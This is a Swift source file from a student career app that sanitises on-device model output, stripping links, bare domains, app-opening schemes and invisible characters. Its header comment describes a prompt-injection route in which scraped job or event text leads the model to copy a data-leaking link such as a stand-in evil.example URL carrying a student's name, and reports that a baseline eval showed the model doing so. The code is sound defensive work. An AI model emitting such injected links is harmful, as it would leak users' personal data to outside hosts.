import Foundation

// What the app does to the model's text before showing it. Plain Foundation, so the eval script
// compiles this exact file too (evals/Sources/CareerPilotEvals/AIDisplay.swift is a link to it).
//
// Safety: the model reads text the student didn't write (job titles and companies from careers
// pages, event descriptions from Stanford's calendar). If that text carries a prompt injection,
// the way it could get the student's data out is a link: "[Verify profile](evil.example/?n=Olivia)"
// that the student taps. The first baseline eval showed the on-device model copies such links
// into its answers every time (evals/results/1-baseline). So no AI text the app shows can contain
// a working link: links become their label, bare web addresses become "[link removed]", and the
// chat's Markdown is rendered with every link attribute removed. The model has no other way to
// reach the outside world (no tools, no network), so this closes the "external communication" leg.

enum AIDisplay {
    static let removed = "[link removed]"

    /// Markdown links and images: [label](target) and ![alt](target).
    private static let markdownLink = #"!?\[([^\]]*)\]\([^)]*\)"#
    /// <https://...> autolinks, http(s)://..., www.... Also glued to a word ("nowhttps://…").
    private static let webAddress = #"<?(?:https?://|www\.)[^\s>)]+>?"#
    /// Bare domains like careerverify.example/v?n=Olivia (no scheme), which some apps auto-link.
    /// Checked one word at a time, with no nested repeats, so a long "a-a.-a.-a…" can't make the
    /// regex backtrack for seconds (the fuzz check found 20 s on 200 KB with the old pattern).
    private static let domainInWord = #"\b(?:[a-z0-9-]+\.)+(?:com|org|net|io|co|edu|gov|us|uk|example|ly|ai|app|dev|me|info|xyz|link|site|online)\b(?:/[^\s)]*[^\s).,!?;:'"])?"#
    /// mailto:, tel:, sms: and other schemes that open another app, also glued to a word. "data:" only
    /// as a real data URL, so "metadata: …" is kept.
    private static let otherScheme = #"(?:mailto|tel|sms|javascript|vbscript|file):[^\s)]+|data:[a-z]+/[^\s)]+"#

    /// Text with every link turned into plain text.
    static func clean(_ text: String) -> String {
        // Fullwidth letters and other dots ("ｅｖｉｌ．ｃｏｍ", "evil。com") become plain ones first.
        let plainDots = visible(text.precomposedStringWithCompatibilityMapping
            .replacingOccurrences(of: "[。｡．]", with: ".", options: .regularExpression))
        var t = plainDots.replacingOccurrences(of: markdownLink, with: "$1", options: .regularExpression)
        for pattern in [webAddress, otherScheme] {
            t = t.replacingOccurrences(of: pattern, with: removed, options: [.regularExpression, .caseInsensitive])
        }
        return noBareDomains(t)
    }

    /// Without invisible characters (zero-width spaces, direction marks) that can hide a link
    /// ("e\u{200B}vil.com"). The zero-width joiner stays between emoji (👩🏽‍💻) but not next to letters.
    static func visible(_ text: String) -> String {
        // First every invisible character but the joiner, then joiners that aren't between two emoji or
        // other non-ASCII characters (decided on what's left, so cleaning twice gives the same text).
        let first = Array(text.unicodeScalars.filter { $0.value != 0 && ($0.properties.generalCategory != .format || $0.value == 0x200D) })
        var kept = String.UnicodeScalarView()
        for (i, u) in first.enumerated() {
            if u.value == 0x200D {
                let before = kept.last, after = i + 1 < first.count ? first[i + 1] : nil
                guard let before, let after, !before.isASCII, !after.isASCII, after.value != 0x200D else { continue }
            }
            kept.append(u)
        }
        return String(kept)
    }

    /// Removes bare domains word by word. A word over 300 characters with a dot in it is removed whole.
    private static func noBareDomains(_ text: String) -> String {
        var out = ""
        var word = ""
        func flush() {
            guard !word.isEmpty else { return }
            if word.count > 300 { out += word.contains(".") ? removed : word }
            else if word.contains(".") {
                out += word.replacingOccurrences(of: domainInWord, with: removed, options: [.regularExpression, .caseInsensitive])
            } else { out += word }
            word = ""
        }
        for c in text {
            if c.isWhitespace { flush(); out.append(c) } else { word.append(c) }
        }
        flush()
        return out
    }

    /// The chat bubble's text: keeps the **bold** and *italics* the model writes, never a link.
    static func attributed(_ text: String) -> AttributedString {
        let cleaned = clean(text)
        var result = (try? AttributedString(
            markdown: cleaned,
            options: .init(interpretedSyntax: .inlineOnlyPreservingWhitespace))) ?? AttributedString(cleaned)
        for run in result.runs where run.link != nil {
            result[run.range].link = nil
        }
        return result
    }
}
